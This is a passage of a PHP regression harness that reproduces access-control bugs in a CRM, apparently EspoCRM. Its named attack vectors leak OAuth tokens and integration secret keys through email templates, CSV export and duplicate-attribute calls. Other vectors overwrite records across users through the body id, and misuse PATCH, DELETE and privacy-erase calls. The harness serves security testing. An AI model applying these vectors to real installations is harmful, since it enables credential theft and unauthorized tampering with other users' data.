            'body' => 'Acct={{name}}; EA={{accessToken}}|{{refreshToken}}; INT={{secretKey}}',
            'isHtml' => false,
        ]);
        $secretTplId = $secretTpl->getId();

        $attackerApp = reproBootAuthenticatedApp($applicationParams, $attackerUserName, $password);
        $superAdminApp = reproBootAuthenticatedApp($applicationParams, $superAdminUserName, $password);

        /** @var ExternalAccountController $attackerEaCtrl */
        $attackerEaCtrl = $attackerApp->getInjectableFactory()->create(ExternalAccountController::class);

        /**
         * @param array<string, mixed> $bodyPayload
         * @param array<string, string> $routeParams
         */
        $makeJsonRequest = static function (
            string $method,
            string $uri,
            array $bodyPayload,
            array $routeParams = [],
        ): RequestWrapper {
            $psrReq = (new ServerRequestFactory())
                ->createServerRequest($method, $uri)
                ->withHeader('Content-Type', 'application/json');
            $psrReq->getBody()->write(json_encode($bodyPayload, JSON_THROW_ON_ERROR));
            $psrReq->getBody()->rewind();

            return new RequestWrapper($psrReq, '', $routeParams);
        };

        // --- Positive Control 1: Attacker updates own ExternalAccount without id and with matching id ---
        try {
            $respNoId = $attackerEaCtrl->putActionUpdate(
                $makeJsonRequest('PUT', '/api/v1/ExternalAccount/' . $attackerEaId, ['enabled' => true], ['id' => $attackerEaId]),
                new ResponseWrapper(new Response()),
            );
            $respSameId = $attackerEaCtrl->putActionUpdate(
                $makeJsonRequest(
                    'PUT',
                    '/api/v1/ExternalAccount/' . $attackerEaId,
                    ['id' => $attackerEaId, 'enabled' => true],
                    ['id' => $attackerEaId],
                ),
                new ResponseWrapper(new Response()),
            );
            $posCtrl1OwnUpdateOk = ($respNoId->id ?? null) === $attackerEaId
                && ($respSameId->id ?? null) === $attackerEaId;

            $respJson = json_encode([$respNoId, $respSameId], JSON_THROW_ON_ERROR);
            $a0OwnResponseLeakedToken = str_contains($respJson, $attackerAccessToken)
                || str_contains($respJson, $attackerRefreshToken);
        } catch (Throwable) {
            $posCtrl1OwnUpdateOk = false;
        }

        // --- Positive Control 2: Super-Admin reads Integration GoogleReCaptcha (siteKey present, secretKey stripped) ---
        /** @var IntegrationService $superIntSvc */
        $superIntSvc = $superAdminApp->getInjectableFactory()->create(IntegrationService::class);
        try {
            $intEntity = $superIntSvc->read('GoogleReCaptcha');
            $posCtrl2IntReadOk = $intEntity->get('siteKey') === $recaptchaSiteKey
                && !$intEntity->has('secretKey');
        } catch (Throwable) {
            $posCtrl2IntReadOk = false;
        }

        // --- Positive Control 3: Attacker renders $secretTpl against $posAccount ---
        /** @var EmailTemplateProcessor $attackerTplProc */
        $attackerTplProc = $attackerApp->getInjectableFactory()->create(EmailTemplateProcessor::class);
        try {
            $posTplRes = $attackerTplProc->process(
                $secretTpl,
                EmailTemplateParams::create()->withApplyAcl(true),
                EmailTemplateData::create()
                    ->withParentType(Account::ENTITY_TYPE)
                    ->withParentId($posAccountId),
            );
            $posCtrl3EmailTplOk = str_contains($posTplRes->getBody(), 'BUG49 Positive Account');
        } catch (Throwable) {
            $posCtrl3EmailTplOk = false;
        }

        // --- Positive Control 4: Attacker erases $posAccount.description via DataPrivacy\Erasor ---
        /** @var DataPrivacyErasor $attackerErasor */
        $attackerErasor = $attackerApp->getInjectableFactory()->create(DataPrivacyErasor::class);
        try {
            $attackerErasor->erase(Account::ENTITY_TYPE, $posAccountId, ['description']);
            $accDescQ = $em->getQueryBuilder()
                ->select(['description'])
                ->from(Account::ENTITY_TYPE)
                ->where(['id' => $posAccountId])
                ->build();
            $accDescAfter = $em->getQueryExecutor()->execute($accDescQ)->fetchColumn();
            $posCtrl4DataPrivacyOk = $accDescAfter === null;
        } catch (Throwable) {
            $posCtrl4DataPrivacyOk = false;
        }

        // =====================================================================
        // STRICT VECTOR ORDER: Read/Exfil vectors BEFORE destructive writes!
        // =====================================================================

        // --- Vector B1: Attacker postActionGetDuplicateAttributes(['id' => $superAdminEaId]) ---
        try {
            $dupResp = $attackerEaCtrl->postActionGetDuplicateAttributes(
                $makeJsonRequest('POST', '/api/v1/ExternalAccount/action/getDuplicateAttributes', ['id' => $superAdminEaId]),
            );
            $dupJson = json_encode($dupResp, JSON_THROW_ON_ERROR);
            $b1DupLeakedToken = str_contains($dupJson, $superAccessToken)
                || str_contains($dupJson, $superRefreshToken);
        } catch (Forbidden) {
            $b1DupThrewForbidden = true;
        }

        // --- Vector B3: Attacker ExportService::process('ExternalAccount' & 'Integration') ---
        /** @var ExportService $attackerExportSvc */
        $attackerExportSvc = $attackerApp->getInjectableFactory()->create(ExportService::class);
        try {
            $expRes = $attackerExportSvc->process(
                ExportParams::create(ExternalAccount::ENTITY_TYPE)
                    ->withFormat('csv')
                    ->withAttributeList(['id', 'enabled', 'data']),
                ExportServiceParams::create(),
            );
            $expInner = $expRes->getResult();
            if ($expInner !== null) {
                $exportAttachmentId = $expInner->getAttachmentId();
                /** @var ?Attachment $expAtt */
                $expAtt = $em->getRDBRepositoryByClass(Attachment::class)->getById($exportAttachmentId);
                if ($expAtt instanceof Attachment && $fileStorage->exists($expAtt)) {
                    $csvBody = $fileStorage->getContents($expAtt);
                    $b3ExportLeakedToken = str_contains($csvBody, $superAccessToken)
                        || str_contains($csvBody, $superRefreshToken);
                }
            }
        } catch (Forbidden) {
            $b3ExportThrewForbidden = true;
        }

        // ExportService::process('Integration') as Super-Admin (Integration.data is jsonObject,
        // bypassing Export.php PASSWORD check on HEAD; blocked via recordDefs/Integration.json exportDisabled on fix).
        /** @var ExportService $superExportSvc */
        $superExportSvc = $superAdminApp->getInjectableFactory()->create(ExportService::class);
        try {
            $intExpRes = $superExportSvc->process(
                ExportParams::create(Integration::ENTITY_TYPE)
                    ->withFormat('csv')
                    ->withAttributeList(['id', 'enabled', 'data']),
                ExportServiceParams::create(),
            );
            $intExpInner = $intExpRes->getResult();
            if ($intExpInner !== null) {
                $intExportAttachmentId = $intExpInner->getAttachmentId();
                /** @var ?Attachment $intExpAtt */
                $intExpAtt = $em->getRDBRepositoryByClass(Attachment::class)->getById($intExportAttachmentId);
                if ($intExpAtt instanceof Attachment && $fileStorage->exists($intExpAtt)) {
                    $intCsvBody = $fileStorage->getContents($intExpAtt);
                    $b3IntExportLeakedSecret = str_contains($intCsvBody, $recaptchaSecretKey);
                }
            }
        } catch (Forbidden) {
            $b3IntExportThrewForbidden = true;
        }

        // --- Vector C1a: Attacker EmailTemplateProcessor with parent ExternalAccount/$superAdminEaId ---
        try {
            $c1aRes = $attackerTplProc->process(
                $secretTpl,
                EmailTemplateParams::create()->withApplyAcl(true),
                EmailTemplateData::create()
                    ->withParentType(ExternalAccount::ENTITY_TYPE)
                    ->withParentId($superAdminEaId),
            );
            $c1aText = $c1aRes->getSubject() . ' ' . $c1aRes->getBody();
            $c1aTplEaLeakedToken = str_contains($c1aText, $superAccessToken)
                || str_contains($c1aText, $superRefreshToken);
        } catch (Forbidden) {
            $c1aTplEaLeakedToken = false;
        }

        // --- Vector C1b: Super-Admin EmailTemplateProcessor with parent Integration/GoogleReCaptcha ---
        /** @var EmailTemplateProcessor $superTplProc */
        $superTplProc = $superAdminApp->getInjectableFactory()->create(EmailTemplateProcessor::class);
        try {
            $c1bRes = $superTplProc->process(
                $secretTpl,
                EmailTemplateParams::create()->withApplyAcl(true),
                EmailTemplateData::create()
                    ->withParentType(Integration::ENTITY_TYPE)
                    ->withParentId('GoogleReCaptcha'),
            );
            $c1bText = $c1bRes->getSubject() . ' ' . $c1bRes->getBody();
            $c1bTplIntLeakedSecret = str_contains($c1bText, $recaptchaSecretKey);
        } catch (Forbidden) {
            $c1bTplIntLeakedSecret = false;
        }

        // =====================================================================
        // Destructive write vectors (after all read/exfil checks completed)
        // =====================================================================

        // --- Vector C2 (run BEFORE A1/B2-patch so canonical unset($data->id) on $attackerEaId cannot wipe $attackerAccessToken first) ---
        // Attacker DataPrivacyErasor::erase('ExternalAccount', $attackerEaId, ['isLocked'] & ['data'])
        $c2IsLockedReachedDbWrite = false;
        try {
            $attackerErasor->erase(ExternalAccount::ENTITY_TYPE, $attackerEaId, ['isLocked']);
            $c2IsLockedReachedDbWrite = true;
        } catch (Forbidden) {
            $c2EraseThrewForbidden = true;
        } catch (Throwable $e) {
            // In strict MariaDB, unpatched Erasor bypasses ACL and tries `SET is_locked = NULL` (SQL 1048 NOT NULL).
            if ($e instanceof \PDOException && str_contains($e->getMessage(), 'is_locked')) {
                $c2IsLockedReachedDbWrite = true;
            } else {
                throw $e;
            }
        }
        $attackerEaAfterErase = $fetchRawEa($attackerEaId);
        $c2UnlockedAttackerEa = $c2IsLockedReachedDbWrite
            || !$c2EraseThrewForbidden
            || $attackerEaAfterErase === null
            || !(bool) ($attackerEaAfterErase['isLocked'] ?? false);

        try {
            $attackerErasor->erase(ExternalAccount::ENTITY_TYPE, $attackerEaId, ['data']);
        } catch (Forbidden) {
            $c2EraseDataThrewForbidden = true;
        }
        $attackerEaAfterDataErase = $fetchRawEa($attackerEaId);
        $attackerDataAfterErase = is_string($attackerEaAfterDataErase['data'] ?? null)
            ? $attackerEaAfterDataErase['data']
            : '';
        $c2WipedAttackerData = !$c2EraseDataThrewForbidden
            || $attackerEaAfterDataErase === null
            || !str_contains($attackerDataAfterErase, $attackerAccessToken);

        // --- Vector A1: Attacker PUT /ExternalAccount/{attackerEaId} with body id => $superAdminEaId ---
        // Accepts EITHER explicit rejection (Forbidden|BadRequest) OR canonical unset($data->id) pinning update to route $attackerEaId
        // while keeping $superAdminEaId 100% untouched in MariaDB (mirrors Core\Record\Service::update() & BUG-44).
        $a1ReturnedId = null;
        try {
            $a1Res = $attackerEaCtrl->putActionUpdate(
                $makeJsonRequest(
                    'PUT',
                    '/api/v1/ExternalAccount/' . $attackerEaId,
                    ['id' => $superAdminEaId, 'enabled' => false],
                    ['id' => $attackerEaId],
                ),
                new ResponseWrapper(new Response()),
            );
            $a1ReturnedId = isset($a1Res->id) && is_string($a1Res->id) ? $a1Res->id : null;
        } catch (Forbidden|BadRequest) {
            $a1BodyIdThrewForbidden = true;
        }
        $superEaAfter = $fetchRawEa($superAdminEaId);
        $superEaDataAfter = is_string($superEaAfter['data'] ?? null) ? $superEaAfter['data'] : '';
        $a1PinnedToRoute = !$a1BodyIdThrewForbidden && $a1ReturnedId === $attackerEaId;
        $a1SuperAdminWiped = (!$a1BodyIdThrewForbidden && !$a1PinnedToRoute)
            || $superEaAfter === null
            || !(bool) ($superEaAfter['enabled'] ?? false)
            || !str_contains($superEaDataAfter, $superAccessToken);

        // --- Vector B2: Attacker cross-user PATCH (body-id) + Record\Service::update + DELETE on $victimEaId ---
        $b2PatchReturnedId = null;
        try {
            $b2PatchRes = $attackerEaCtrl->patchActionUpdate(
                $makeJsonRequest(
                    'PATCH',
                    '/api/v1/ExternalAccount/' . $attackerEaId,
                    ['id' => $victimEaId, 'enabled' => false],
                    ['id' => $attackerEaId],
                ),
                new ResponseWrapper(new Response()),
            );
            $b2PatchReturnedId = isset($b2PatchRes->id) && is_string($b2PatchRes->id) ? $b2PatchRes->id : null;
        } catch (Forbidden|BadRequest) {
            $b2PatchThrewForbidden = true;
        }
        $victimAfterPatch = $fetchRawEa($victimEaId);
        $b2PatchPinnedToRoute = !$b2PatchThrewForbidden && $b2PatchReturnedId === $attackerEaId;
        $b2PatchMutatedVictim = (!$b2PatchThrewForbidden && !$b2PatchPinnedToRoute)
            || $victimAfterPatch === null
            || !(bool) ($victimAfterPatch['enabled'] ?? false);
        // Reset victim row back to enabled=true so Record\Service::update tests an independent clean state.
        if ($victimAfterPatch !== null && !(bool) ($victimAfterPatch['enabled'] ?? false)) {
            $resetVictimQ = $em->getQueryBuilder()
                ->update()
                ->in(ExternalAccount::ENTITY_TYPE)
                ->set(['enabled' => true])
                ->where(['id' => $victimEaId])
                ->build();
            $em->getQueryExecutor()->execute($resetVictimQ);
        }

        /** @var ServiceContainer $attackerRecServices */
        $attackerRecServices = $attackerApp->getContainer()->get('recordServiceContainer');
        $attackerEaRecSvc = $attackerRecServices->get(ExternalAccount::ENTITY_TYPE);
        try {
            $attackerEaRecSvc->update($victimEaId, (object) ['enabled' => false], UpdateParams::create());
        } catch (Forbidden) {
            $b2RecordSvcUpdThrewForbidden = true;
        } catch (\PDOException $e) {
            // On unpatched HEAD, Core\Record\Service::update() commits enabled=0 to external_account first
            // and then fails inserting the 25-char ExternalAccount ID into action_history_record.target_id (VARCHAR 17).
            $victimCheck = $fetchRawEa($victimEaId);
            if ($victimCheck === null || (bool) ($victimCheck['enabled'] ?? false)) {
                throw $e;
            }
        }
        $victimAfterRecUpd = $fetchRawEa($victimEaId);
        $b2RecordSvcUpdMutatedVictim = !$b2RecordSvcUpdThrewForbidden
            || $victimAfterRecUpd === null
            || !(bool) ($victimAfterRecUpd['enabled'] ?? false);

        try {
            $attackerEaCtrl->deleteActionDelete(
                $makeJsonRequest('DELETE', '/api/v1/ExternalAccount/' . $victimEaId, [], ['id' => $victimEaId]),
                new ResponseWrapper(new Response()),
            );
        } catch (Forbidden) {
            $b2DeleteThrewForbidden = true;
        } catch (\PDOException $e) {
            // On unpatched HEAD, Core\Record\Service::delete() commits deleted=1 to external_account first
            // and then fails inserting the 25-char ExternalAccount ID into action_history_record.target_id (VARCHAR 17).
            $victimCheck = $fetchRawEa($victimEaId);
            if ($victimCheck === null || !(bool) ($victimCheck['deleted'] ?? false)) {
                throw $e;
            }
        }
        $victimAfterDel = $fetchRawEa($victimEaId);
        $b2DeleteVictimDeleted = !$b2DeleteThrewForbidden
            || $victimAfterDel === null
            || (bool) ($victimAfterDel['deleted'] ?? false);

        // --- Vector C3: Super-Admin Services\Integration::update('GoogleMaps', ['id' => 'GoogleReCaptcha', 'enabled' => true]) ---
        // Accepts EITHER Forbidden|BadRequest OR canonical unset($data->id) pinning update to 'GoogleMaps' while leaving GoogleReCaptcha disabled.
        $c3ReturnedId = null;
        try {
            $c3Updated = $superIntSvc->update('GoogleMaps', (object) ['id' => 'GoogleReCaptcha', 'enabled' => true]);
            $c3ReturnedId = $c3Updated->getId();
        } catch (Throwable $e) {
            if ($e instanceof Forbidden || $e instanceof BadRequest) {
                $c3IntBodyIdThrewForbidden = true;
            } else {
                throw $e;
            }
        }
        $recaptchaQ = $em->getQueryBuilder()
            ->select(['enabled'])
            ->from(Integration::ENTITY_TYPE)
            ->where(['id' => 'GoogleReCaptcha'])
            ->withDeleted()
            ->build();
        $recaptchaEnabledAfter = (bool) $em->getQueryExecutor()->execute($recaptchaQ)->fetchColumn();
        $c3PinnedToRoute = !$c3IntBodyIdThrewForbidden && $c3ReturnedId === 'GoogleMaps';
        $c3ReCaptchaMutated = (!$c3IntBodyIdThrewForbidden && !$c3PinnedToRoute) || $recaptchaEnabledAfter;
    } finally {
        reproRunCleanupSteps(
            static function () use ($googleMetaPath, $googleMetaExisted, $googleMetaOriginalBytes, $rootDataManager, $rootMetadata): void {
                if ($googleMetaExisted && is_string($googleMetaOriginalBytes)) {
                    file_put_contents($googleMetaPath, $googleMetaOriginalBytes);
                } elseif (is_file($googleMetaPath)) {
                    unlink($googleMetaPath);
                }
                $rootDataManager->clearCache();
                $rootMetadata->init();
            },
            static function () use ($setupApp, $hadConfigIntegrations, $origConfigIntegrations): void {
                /** @var ConfigWriter $cw */
                $cw = $setupApp->getInjectableFactory()->create(ConfigWriter::class);
                if ($hadConfigIntegrations) {
                    $cw->set('integrations', $origConfigIntegrations);
                } else {
                    $cw->remove('integrations');
                }
                $cw->save();
            },
            static function () use ($em, $origIntegrationRows): void {
                foreach ($origIntegrationRows as $intId => $origRow) {
                    if ($origRow === null) {
                        $delQ = $em->getQueryBuilder()
                            ->delete()
                            ->from(Integration::ENTITY_TYPE)
                            ->where(['id' => $intId])
                            ->build();
                        $em->getQueryExecutor()->execute($delQ);
                    } else {
                        $updQ = $em->getQueryBuilder()
                            ->update()
                            ->in(Integration::ENTITY_TYPE)
                            ->set([
                                'enabled' => (bool) $origRow['enabled'],
                                'data' => $origRow['data'],
                                'deleted' => (bool) $origRow['deleted'],
                            ])
                            ->where(['id' => $intId])
                            ->build();
                        $em->getQueryExecutor()->execute($updQ);
                    }
                }
            },
            static function () use ($em, $fileStorage, $exportAttachmentId, $intExportAttachmentId): void {
                foreach ([$exportAttachmentId, $intExportAttachmentId] as $attId) {
                    if ($attId === null) {
                        continue;
                    }
                    $attQuery = $em->getQueryBuilder()
                        ->select()
                        ->from(Attachment::ENTITY_TYPE)
                        ->where(['id' => $attId])
                        ->withDeleted()
                        ->build();
                    $att = $em->getRDBRepositoryByClass(Attachment::class)
                        ->clone($attQuery)
                        ->findOne();
                    if ($att instanceof Attachment) {
                        if (!$att->get('deleted')) {
                            $em->removeEntity($att);
                        }
                        if ($fileStorage->exists($att)) {
                            $fileStorage->unlink($att);
                        }
                    }
                }
            },
            static function () use ($em, $superAdminEaId, $victimEaId, $attackerEaId): void {
                $eaIds = array_values(array_filter(
                    [$superAdminEaId, $victimEaId, $attackerEaId],
                    static fn (?string $v): bool => $v !== null,
                ));
                if ($eaIds !== []) {
                    $delQ = $em->getQueryBuilder()
                        ->delete()
                        ->from(ExternalAccount::ENTITY_TYPE)
                        ->where(['id' => $eaIds])
                        ->build();
                    $em->getQueryExecutor()->execute($delQ);
                }
            },
            static function () use ($em, $posAccountId, $secretTplId): void {
                if ($secretTplId !== null) {
                    $tpl = $em->getEntityById(EmailTemplate::ENTITY_TYPE, $secretTplId);
                    if ($tpl !== null) {
                        $em->removeEntity($tpl);
                    }
                }
                if ($posAccountId !== null) {
                    $acc = $em->getEntityById(Account::ENTITY_TYPE, $posAccountId);
                    if ($acc !== null) {
                        $em->removeEntity($acc);
                    }
                }
            },
            static function () use ($em, $superAdminId, $victimId, $attackerId): void {
                foreach ([$superAdminId, $victimId, $attackerId] as $uid) {
                    if ($uid === null) {
                        continue;
                    }
                    $u = $em->getEntityById(User::ENTITY_TYPE, $uid);
                    if ($u !== null) {
                        $em->removeEntity($u);
                    }
                }
            },
            static function () use ($em, $victimUserName, $attackerUserName): void {
                foreach ([$victimUserName . '_role', $attackerUserName . '_role'] as $roleName) {
                    $r = $em->getRDBRepositoryByClass(Role::class)
                        ->where(['name' => $roleName])
                        ->findOne();
                    if ($r !== null) {
                        $em->removeEntity($r);
                    }
                }
            },
        );
    }

    $allPosCtrlsOk = $posCtrl1OwnUpdateOk
        && $posCtrl2IntReadOk
        && $posCtrl3EmailTplOk
        && $posCtrl4DataPrivacyOk;

    $b2Reproduced = $b2PatchMutatedVictim || $b2RecordSvcUpdMutatedVictim || $b2DeleteVictimDeleted;
    $anyReproduced = $a0OwnResponseLeakedToken
        || $b1DupLeakedToken
        || !$b1DupThrewForbidden
        || $b3ExportLeakedToken
        || !$b3ExportThrewForbidden
        || $b3IntExportLeakedSecret
        || !$b3IntExportThrewForbidden
        || $c1aTplEaLeakedToken
        || $c1bTplIntLeakedSecret
        || $a1SuperAdminWiped
        || $b2Reproduced
        || $c2UnlockedAttackerEa
        || $c2WipedAttackerData
        || $c3ReCaptchaMutated;

    if (!$allPosCtrlsOk) {
        $status = 'ERROR';
    } elseif ($anyReproduced) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_49_ID,
        'status' => $status,
        'expected' => 'Own ExternalAccount update (with/without matching id), Super-Admin Integration read (secretKey stripped), '
            . 'Account EmailTemplate render, and Account DataPrivacy erase all succeed (positive controls); own-update secret '
            . 'echo, getDuplicateAttributes/Export/EmailTemplate OAuth2 & secretKey leaks, ExternalAccount/Integration body-id '
            . 'cross-record overwrite, cross-user Record/DELETE/PATCH mutation, and DataPrivacy erase on ExternalAccount must all '
            . 'be blocked/stripped.',
        'actual' => sprintf(
            'ctrls(ownUpd=%s, intRead=%s, tplAcc=%s, eraseAcc=%s); '
            . 'A0_echo=%s B1_dup=%s B3(ea=%s,int=%s) C1a_eaTpl=%s C1b_intTpl=%s A1_bodyId=%s '
            . 'B2(patch=%s,recUpd=%s,del=%s) C2_eraseEa=%s C3_intBodyId=%s.',
            $posCtrl1OwnUpdateOk ? 'YES' : 'NO',
            $posCtrl2IntReadOk ? 'YES' : 'NO',
            $posCtrl3EmailTplOk ? 'YES' : 'NO',
            $posCtrl4DataPrivacyOk ? 'YES' : 'NO',
            $a0OwnResponseLeakedToken ? 'LEAK' : 'OK',
            ($b1DupLeakedToken || !$b1DupThrewForbidden) ? 'REPRO' : 'BLOCKED',
            ($b3ExportLeakedToken || !$b3ExportThrewForbidden) ? 'REPRO' : 'BLOCKED',
            ($b3IntExportLeakedSecret || !$b3IntExportThrewForbidden) ? 'REPRO' : 'BLOCKED',
            $c1aTplEaLeakedToken ? 'LEAK' : 'STRIPPED',
            $c1bTplIntLeakedSecret ? 'LEAK' : 'STRIPPED',
            $a1SuperAdminWiped ? 'REPRO' : 'BLOCKED',
            $b2PatchMutatedVictim ? 'REPRO' : 'BLOCKED',
            $b2RecordSvcUpdMutatedVictim ? 'REPRO' : 'BLOCKED',
            $b2DeleteVictimDeleted ? 'REPRO' : 'BLOCKED',
            ($c2UnlockedAttackerEa || $c2WipedAttackerData) ? 'REPRO' : 'BLOCKED',
            $c3ReCaptchaMutated ? 'REPRO' : 'BLOCKED',
        ),
        'evidence' => [
            'posCtrl1OwnUpdateOk' => $posCtrl1OwnUpdateOk,
            'a0OwnResponseLeakedToken' => $a0OwnResponseLeakedToken,
            'posCtrl2IntReadOk' => $posCtrl2IntReadOk,
            'posCtrl3EmailTplOk' => $posCtrl3EmailTplOk,
            'posCtrl4DataPrivacyOk' => $posCtrl4DataPrivacyOk,
            'b1DupThrewForbidden' => $b1DupThrewForbidden,
            'b1DupLeakedToken' => $b1DupLeakedToken,
            'b3ExportThrewForbidden' => $b3ExportThrewForbidden,
            'b3ExportLeakedToken' => $b3ExportLeakedToken,
            'b3IntExportThrewForbidden' => $b3IntExportThrewForbidden,
            'b3IntExportLeakedSecret' => $b3IntExportLeakedSecret,
            'c1aTplEaLeakedToken' => $c1aTplEaLeakedToken,
            'c1bTplIntLeakedSecret' => $c1bTplIntLeakedSecret,
            'a1BodyIdThrewForbidden' => $a1BodyIdThrewForbidden,
            'a1SuperAdminWiped' => $a1SuperAdminWiped,
            'b2PatchThrewForbidden' => $b2PatchThrewForbidden,
            'b2PatchMutatedVictim' => $b2PatchMutatedVictim,
            'b2RecordSvcUpdThrewForbidden' => $b2RecordSvcUpdThrewForbidden,
            'b2RecordSvcUpdMutatedVictim' => $b2RecordSvcUpdMutatedVictim,
            'b2DeleteThrewForbidden' => $b2DeleteThrewForbidden,
            'b2DeleteVictimDeleted' => $b2DeleteVictimDeleted,
            'c2EraseThrewForbidden' => $c2EraseThrewForbidden,
            'c2UnlockedAttackerEa' => $c2UnlockedAttackerEa,
            'c2EraseDataThrewForbidden' => $c2EraseDataThrewForbidden,
            'c2WipedAttackerData' => $c2WipedAttackerData,
            'c3IntBodyIdThrewForbidden' => $c3IntBodyIdThrewForbidden,
            'c3ReCaptchaMutated' => $c3ReCaptchaMutated,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-50:
 *   DashboardTemplate scoped-admin & Dashboard\Service ACL bypass:
 *   - Vector A1: Scoped-Admin (OAuth2 scopes = `[Account]`, `Acl::checkAdmin() === false`) runs
 *     `MassAction delete` on `DashboardTemplate`.
 *   - Vector A2: Scoped-Admin runs `Export` on `DashboardTemplate` and exfiltrates template names.
 *   - Vector A3: Scoped-Admin updates a `DashboardTemplate` via `Record\Service::update()`.
 *   - Vector A4: Scoped-Admin calls `Dashboard\Service::deployTemplateToUsers()` &
 *     `deployTemplateToTeam()` directly and overwrites `$targetUser`'s `Preferences.dashboardLayout`
 *     (while `Controllers\DashboardTemplate` controller-level `isEffectiveAdmin()` check is verified
 *     as a contrast/regression guard).
 *   - Vector B1: Regular non-admin calls `Dashboard\Service::deployTemplateToUsers()` &
 *     `deployTemplateToTeam()` directly and overwrites `$targetUser`'s `Preferences.dashboardLayout`.
 *   - Vector B2: Full regular admin calls `Controllers\DashboardTemplate::postActionDeployToUsers()`
 *     & `postActionDeployToTeam()` targeting a `SuperAdmin` / `$superTeam` and overwrites
 *     `$superAdmin`'s `Preferences.dashboardLayout`.
 *
 * @return array<string, mixed>
 */
function runBug50DashboardTemplateScopedAdminAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_50_ID];
    $password = 'Bug50Pass123!';
    $superAdminUserName = 'repro_bug50_superadmin';
    $regularAdminUserName = 'repro_bug50_admin';
    $regularUserName = 'repro_bug50_regular';
    $targetUserName = 'repro_bug50_target';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    /** @var FileStorageManager $fileStorage */
    $fileStorage = $setupApp->getContainer()->get('fileStorageManager');
    $passwordHash = new PasswordHash($config);

    $superAdminId = null;
    $regularAdminId = null;
    $regularUserId = null;
    $targetUserId = null;
    $targetTeamId = null;
    $superTeamId = null;
    $tplMassDelId = null;
    $tplExportId = null;
    $tplUpdateId = null;
    $tplDeployId = null;
    $posCtrlTplId = null;
    $posExportAttId = null;
    $scopedExportAttId = null;
    $oauthClientId = null;

    $scopedSetupOk = false;
    $posCtrlCrudOk = false;
    $posCtrlExportOk = false;
    $posCtrlDeployOk = false;
    $posCtrlDeployTeamOk = false;
    $posCtrlMassDelOk = false;

    $a1MassDelThrewForbidden = false;
    $a1MassDelDeleted = false;
    $a2ExportThrewForbidden = false;
    $a2ExportLeaked = false;
    $a3UpdateThrewForbidden = false;
    $a3UpdateMutated = false;
    $a4CtrlDeployThrewForbidden = false;
    $a4CtrlDeployOverwrote = false;
    $a4ScopedSvcDeployThrewForbidden = false;
    $a4ScopedSvcDeployOverwrote = false;
    $a4TeamScopedSvcDeployThrewForbidden = false;
    $a4TeamScopedSvcDeployOverwrote = false;
    $b1RegDeployThrewForbidden = false;
    $b1RegDeployOverwrote = false;
    $b1TeamRegDeployThrewForbidden = false;
    $b1TeamRegDeployOverwrote = false;
    $b2SuperDeployThrewForbidden = false;
    $b2SuperDeployOverwrote = false;
    $b2TeamSuperDeployThrewForbidden = false;
    $b2TeamSuperDeployOverwrote = false;

    $readDashboardTabName = static function (string $userId) use ($em): ?string {
        $prefQ = $em->getQueryBuilder()
            ->select(['data'])
            ->from(Preferences::ENTITY_TYPE)
            ->where(['id' => $userId])
            ->build();
        $raw = $em->getQueryExecutor()
            ->execute($prefQ)
            ->fetchColumn();
        if (!is_string($raw) || $raw === '') {
            return null;
        }
        $decoded = json_decode($raw, true);
        if (!is_array($decoded)) {
            return null;
        }
        $layout = $decoded['dashboardLayout'] ?? null;
        if (!is_array($layout) || !isset($layout[0]) || !is_array($layout[0])) {
            return null;
        }
        $tabName = $layout[0]['name'] ?? null;

        return is_string($tabName) ? $tabName : null;
    };

    $resetDashboardLayout = static function (string $userId) use ($em): void {
        /** @var ?Preferences $prefs */
        $prefs = $em->getEntityById(Preferences::ENTITY_TYPE, $userId);
        if (!$prefs instanceof Preferences) {
            throw new RuntimeException("BUG-50 helper failed: could not load Preferences for '{$userId}'.");
        }
        $prefs->set('dashboardLayout', [(object) ['name' => 'Original', 'layout' => []]]);
        $em->saveEntity($prefs);
    };

    /**
     * @param list<string> $userIdList
     */
    $makeDeployRequest = static function (string $templateId, array $userIdList): RequestWrapper {
        $psrReq = (new ServerRequestFactory())
            ->createServerRequest('POST', '/api/v1/DashboardTemplate/action/deployToUsers')
            ->withHeader('Content-Type', 'application/json');
        $psrReq->getBody()->write(json_encode([
            'id' => $templateId,
            'userIdList' => $userIdList,
        ], JSON_THROW_ON_ERROR));
        $psrReq->getBody()->rewind();

        return new RequestWrapper($psrReq);
    };

    $makeDeployTeamRequest = static function (string $templateId, string $teamId): RequestWrapper {
        $psrReq = (new ServerRequestFactory())
            ->createServerRequest('POST', '/api/v1/DashboardTemplate/action/deployToTeam')
            ->withHeader('Content-Type', 'application/json');
        $psrReq->getBody()->write(json_encode([
            'id' => $templateId,
            'teamId' => $teamId,
        ], JSON_THROW_ON_ERROR));
        $psrReq->getBody()->rewind();

        return new RequestWrapper($psrReq);
    };

    try {
        /** @var User $superAdmin */
        $superAdmin = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => $superAdminUserName,
            'firstName' => 'Bug50',
            'lastName' => 'SuperAdmin',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_SUPER_ADMIN,
            User::FIELD_IS_ACTIVE => true,
        ]);
        $superAdminId = $superAdmin->getId();

        /** @var User $regularAdmin */
        $regularAdmin = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => $regularAdminUserName,
            'firstName' => 'Bug50',
            'lastName' => 'Admin',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_ADMIN,
            User::FIELD_IS_ACTIVE => true,
        ]);
        $regularAdminId = $regularAdmin->getId();

        $regularUser = reproCreateRegularUserWithRole($setupApp, $regularUserName, $password, []);
        $regularUserId = $regularUser->getId();

        $targetUser = reproCreateRegularUserWithRole($setupApp, $targetUserName, $password, []);
        $targetUserId = $targetUser->getId();

        /** @var Team $targetTeam */
        $targetTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG50 Target Team']);
        $targetTeamId = $targetTeam->getId();
        $em->getRDBRepository(User::ENTITY_TYPE)->getRelation($targetUser, 'teams')->relateById($targetTeamId);

        /** @var Team $superTeam */
        $superTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG50 SuperAdmin Team']);
        $superTeamId = $superTeam->getId();
